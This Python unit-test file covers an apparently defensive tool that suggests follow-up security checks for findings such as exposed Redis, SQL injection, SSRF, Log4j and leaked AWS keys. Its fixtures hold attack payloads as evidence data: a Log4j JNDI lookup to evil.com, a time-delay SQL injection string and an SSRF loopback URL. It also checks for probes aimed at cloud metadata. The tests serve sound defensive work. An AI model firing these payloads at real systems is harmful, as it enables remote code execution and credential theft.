"""
Unit and Integration Tests for Milestone 4: Next-Check Advisory Scanner Suggester.
"""

import unittest
from models import SecurityFinding
from ai_advisory.next_check.rule_engine import NextCheckRuleEngine, STANDARD_NEXT_CHECK_RULES
from ai_advisory.next_check.advisor import NextCheckAdvisor
from ai_advisory.next_check.pipeline import NextCheckPipeline
from ai_advisory.next_check.models import (
    NextCheckSuggestion,
    FindingNextCheckPlan,
    BatchNextCheckReport
)


class TestNextCheckEngine(unittest.TestCase):
    """Test suite for deterministic rule matching, safety ratings, and advisory tailoring."""

    def setUp(self):
        self.rule_engine = NextCheckRuleEngine()
        self.advisor = NextCheckAdvisor(provider="offline")
        self.pipeline = NextCheckPipeline(provider="offline")

    def test_rule_catalog_integrity(self):
        """Verify baseline security rule catalog properties."""
        rules = self.rule_engine.get_all_rules()
        self.assertGreaterEqual(len(rules), 10)

        for r in rules:
            self.assertTrue(r.rule_id.startswith("RULE-NC-"))
            self.assertIn(r.safety_rating, ["SAFE_READ_ONLY", "LOW_IMPACT_PROBE", "POTENTIALLY_INTRUSIVE"])
            self.assertIsInstance(r.authorization_required, bool)
            self.assertGreater(len(r.command_template), 5)
            self.assertGreater(len(r.expected_positive_indicator), 5)
            self.assertGreater(len(r.expected_negative_indicator), 5)

    def test_redis_unauthenticated_matching(self):
        """Verify Redis exposed service matches unauthenticated memory inspection and config audit."""
        finding = SecurityFinding(
            id="SEC-TEST-REDIS",
            title="Exposed Unauthenticated Redis Cache Server",
            category="Exposed Services",
            severity="HIGH",
            asset="cache-cluster.internal",
            endpoint="6379/tcp",
            timestamp="2026-11-01T00:00:00Z",
            evidence={"open_ports": [6379], "services": {"6379": "Redis 7.0"}}
        )

        matched = self.rule_engine.match_rules_for_finding(finding)
        rule_ids = [r.rule_id for r in matched]
        self.assertIn("RULE-NC-REDIS-MEM", rule_ids)
        self.assertIn("RULE-NC-REDIS-DIR", rule_ids)

        plan = self.advisor.generate_plan_sync(finding, matched)
        self.assertEqual(plan.finding_id, "SEC-TEST-REDIS")
        self.assertGreaterEqual(plan.total_checks, 2)
        # Check command template populated
        redis_cmds = [s.command_template for s in plan.suggestions if "redis-cli" in s.command_template]
        self.assertTrue(any("cache-cluster.internal" in c and "6379" in c for c in redis_cmds))

    def test_sql_injection_matching(self):
        """Verify SQL injection matches database privilege enumeration and 2nd-order audit."""
        finding = SecurityFinding(
            id="SEC-TEST-SQLI",
            title="Blind SQL Injection in Product Search Filter",
            category="SQL Injection",
            severity="CRITICAL",
            asset="store.corp.internal",
            endpoint="GET /api/catalog/search?category=electronics&sort=price",
            timestamp="2026-11-01T00:00:00Z",
            evidence={"parameter": "sort", "payload": "price; WAITFOR DELAY '0:0:5'--"}
        )

        matched = self.rule_engine.match_rules_for_finding(finding)
        rule_ids = [r.rule_id for r in matched]
        self.assertIn("RULE-NC-SQLI-PRIV", rule_ids)

        plan = self.pipeline.plan_for_finding_sync(finding)
        self.assertEqual(plan.finding_id, "SEC-TEST-SQLI")
        self.assertTrue(any(s.safety_rating == "POTENTIALLY_INTRUSIVE" and s.authorization_required for s in plan.suggestions))
        self.assertTrue(any("sort" in s.command_template for s in plan.suggestions))

    def test_ssrf_matching_and_imds(self):
        """Verify SSRF matches Cloud IMDS token probe and loopback test."""
        finding = SecurityFinding(
            id="SEC-TEST-SSRF",
            title="Server-Side Request Forgery on PDF Webhook Converter",
            category="SSRF",
            severity="HIGH",
            asset="pdf-renderer.internal",
            endpoint="POST /api/v1/convert",
            timestamp="2026-11-01T00:00:00Z",
            evidence={"parameter": "source_url", "payload": "http://127.0.0.1:8080/metrics"}
        )

        matched = self.rule_engine.match_rules_for_finding(finding)
        rule_ids = [r.rule_id for r in matched]
        self.assertIn("RULE-NC-SSRF-IMDS", rule_ids)
        self.assertIn("RULE-NC-SSRF-LOOP", rule_ids)

        plan = self.pipeline.plan_for_finding_sync(finding)
        # Check IMDS command tailored
        imds_sugg = next((s for s in plan.suggestions if "169.254.169.254" in s.command_template), None)
        self.assertIsNotNone(imds_sugg)
        self.assertIn("pdf-renderer.internal", imds_sugg.command_template)
        self.assertIn("source_url", imds_sugg.command_template)

    def test_log4j_egress_and_iam_matching(self):
        """Verify Log4j matches egress firewall isolation and host IAM privilege checks."""
        finding = SecurityFinding(
            id="SEC-TEST-LOG4J",
            title="Remote Code Execution via Apache Log4j",
            category="CVE",
            severity="CRITICAL",
            cve_id="CVE-2021-44228",
            asset="auth.corp.internal",
            endpoint="POST /api/v1/auth/login",
            timestamp="2026-11-01T00:00:00Z",
            evidence={"payload": "${jndi:ldap://evil.com/a}"}
        )

        matched = self.rule_engine.match_rules_for_finding(finding)
        rule_ids = [r.rule_id for r in matched]
        self.assertIn("RULE-NC-LOG4J-EGRESS", rule_ids)
        self.assertIn("RULE-NC-LOG4J-IAM", rule_ids)

        plan = self.pipeline.plan_for_finding_sync(finding)
        egress_sugg = next((s for s in plan.suggestions if s.test_type == "EGRESS_ISOLATION_TEST"), None)
        self.assertIsNotNone(egress_sugg)
        self.assertEqual(egress_sugg.safety_rating, "SAFE_READ_ONLY")
        self.assertFalse(egress_sugg.authorization_required)

    def test_secret_leak_identity_verification(self):
        """Verify AWS secret leak matches sts:GetCallerIdentity and CloudTrail audit."""
        finding = SecurityFinding(
            id="SEC-TEST-KEY",
            title="Plaintext AWS Access Key Committed to Config",
            category="Secret Leak",
            severity="CRITICAL",
            asset="github.corp/payments",
            timestamp="2026-11-01T00:00:00Z",
            evidence={"access_key_preview": "AKIA11223344EXAMPLE"}
        )

        matched = self.rule_engine.match_rules_for_finding(finding)
        rule_ids = [r.rule_id for r in matched]
        self.assertIn("RULE-NC-AWS-IDENTITY", rule_ids)
        self.assertIn("RULE-NC-AWS-AUDIT", rule_ids)

        plan = self.pipeline.plan_for_finding_sync(finding)
        self.assertTrue(any("get-caller-identity" in s.command_template for s in plan.suggestions))
        self.assertTrue(any("AKIA11223344EXAMPLE" in s.command_template for s in plan.suggestions))

    def test_idor_and_cross_tenant_probe(self):
        """Verify IDOR / BOLA finding matches cross-tenant check."""
        finding = SecurityFinding(
            id="SEC-TEST-IDOR",
            title="Broken Object Level Authorization on Invoices",
            category="IDOR/BOLA",
            severity="HIGH",
            asset="billing.corp.internal",
            endpoint="GET /api/v1/invoices/98421",
            timestamp="2026-11-01T00:00:00Z",
            evidence={"target_object_tenant": "tenant_uuid_9941"}
        )

        matched = self.rule_engine.match_rules_for_finding(finding)
        rule_ids = [r.rule_id for r in matched]
        self.assertIn("RULE-NC-IDOR-TENANT", rule_ids)

        plan = self.pipeline.plan_for_finding_sync(finding)
        tenant_sugg = next((s for s in plan.suggestions if s.check_id.endswith("-01")), None)
        self.assertIsNotNone(tenant_sugg)
        self.assertIn("billing.corp.internal", tenant_sugg.command_template)

    def test_generic_fallback_matching(self):
        """Verify an uncategorized finding gracefully falls back to generic baseline scan."""
        finding = SecurityFinding(
            id="SEC-TEST-UNKNOWN",
            title="Anomalous Traffic Observed on Edge Node",
            category="Unknown Anomaly",
            severity="LOW",
            asset="edge-01.internal",
            endpoint="8080/tcp",
            timestamp="2026-11-01T00:00:00Z",
            evidence={}
        )

        matched = self.rule_engine.match_rules_for_finding(finding)
        self.assertEqual(len(matched), 1)
        self.assertEqual(matched[0].rule_id, "RULE-NC-GENERIC-SERVICE")

        plan = self.pipeline.plan_for_finding_sync(finding)
        self.assertEqual(plan.total_checks, 1)
        self.assertEqual(plan.safe_checks_count, 1)
        self.assertIn("edge-01.internal", plan.suggestions[0].command_template)

    def test_batch_next_check_planning(self):
        """Verify batch next-check planning aggregates multiple findings."""
        findings = [
            SecurityFinding(
                id="SEC-B01",
                title="Log4j RCE",
                category="CVE",
                severity="CRITICAL",
                asset="auth.internal",
                timestamp="2026-11-01T00:00:00Z"
            ),
            SecurityFinding(
                id="SEC-B02",
                title="Exposed Redis",
                category="Exposed Services",
                severity="HIGH",
                asset="cache.internal",
                endpoint="6379/tcp",
                timestamp="2026-11-01T00:00:00Z"
            )
        ]

        report = self.pipeline.plan_batch_sync(findings)
        self.assertIsInstance(report, BatchNextCheckReport)
        self.assertEqual(report.total_findings_evaluated, 2)
        self.assertGreater(report.total_checks_generated, 2)
        self.assertEqual(len(report.plans), 2)
        self.assertGreaterEqual(report.safe_read_only_count, 1)


if __name__ == "__main__":
    unittest.main()
